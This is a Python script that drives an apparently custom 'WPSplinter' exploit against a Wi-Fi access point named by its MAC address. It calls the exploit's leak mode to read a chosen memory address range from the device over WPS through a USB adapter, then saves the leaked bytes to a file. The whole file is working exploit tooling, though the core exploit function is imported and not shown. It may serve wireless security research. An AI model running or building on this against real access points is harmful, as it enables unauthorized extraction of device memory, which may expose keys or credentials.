#!/usr/bin/env python3
"""Read one address range through the WPSplinter leak carrier and save raw bytes."""

from __future__ import annotations

import argparse
import asyncio
import hashlib
from pathlib import Path

from wifit3.device.manager import wlan_ifaces
from wifit3.models import AccessPoint

from probe_captures import capture_path
from wifit3_wpsplinter import fire


async def run(args: argparse.Namespace) -> int:
    interfaces = wlan_ifaces()
    matches = [i for i in interfaces if not args.card or args.card.lower() in
               f"{i.name} {i.description}".lower()]
    if not matches:
        print("No matching supported USB adapter")
        return 1
    iface = matches[0]
    if not await iface.connect():
        print(f"Cannot connect to {iface.name}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid,
                     channel=args.channel, wps=True)
    try:
        result = await fire(iface, ap, mode="leak", next_frag=args.address,
                            frag_size=args.length, wait=args.wait)
    finally:
        await iface.close()

    print(result.reply)
    if len(result.leaked) != args.length:
        print(f"Expected {args.length} bytes; received {len(result.leaked)}")
        return 1

    output = args.out or capture_path("ctx", args.ssid, args.address)
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_bytes(result.leaked)
    print(f"Saved {len(result.leaked)} bytes to {output}")
    print(f"SHA-256: {hashlib.sha256(result.leaked).hexdigest()}")
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid", help="target access point MAC address")
    parser.add_argument("--ssid", required=True)
    parser.add_argument("--channel", type=int, required=True)
    parser.add_argument("--card", default="", help="adapter name or description substring")
    parser.add_argument("--address", type=lambda s: int(s, 0), required=True)
    parser.add_argument("--length", type=int, default=512)
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--out", type=Path)
    args = parser.parse_args()
    if not 1 <= args.length <= 1398:
        parser.error("--length must be between 1 and 1398")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
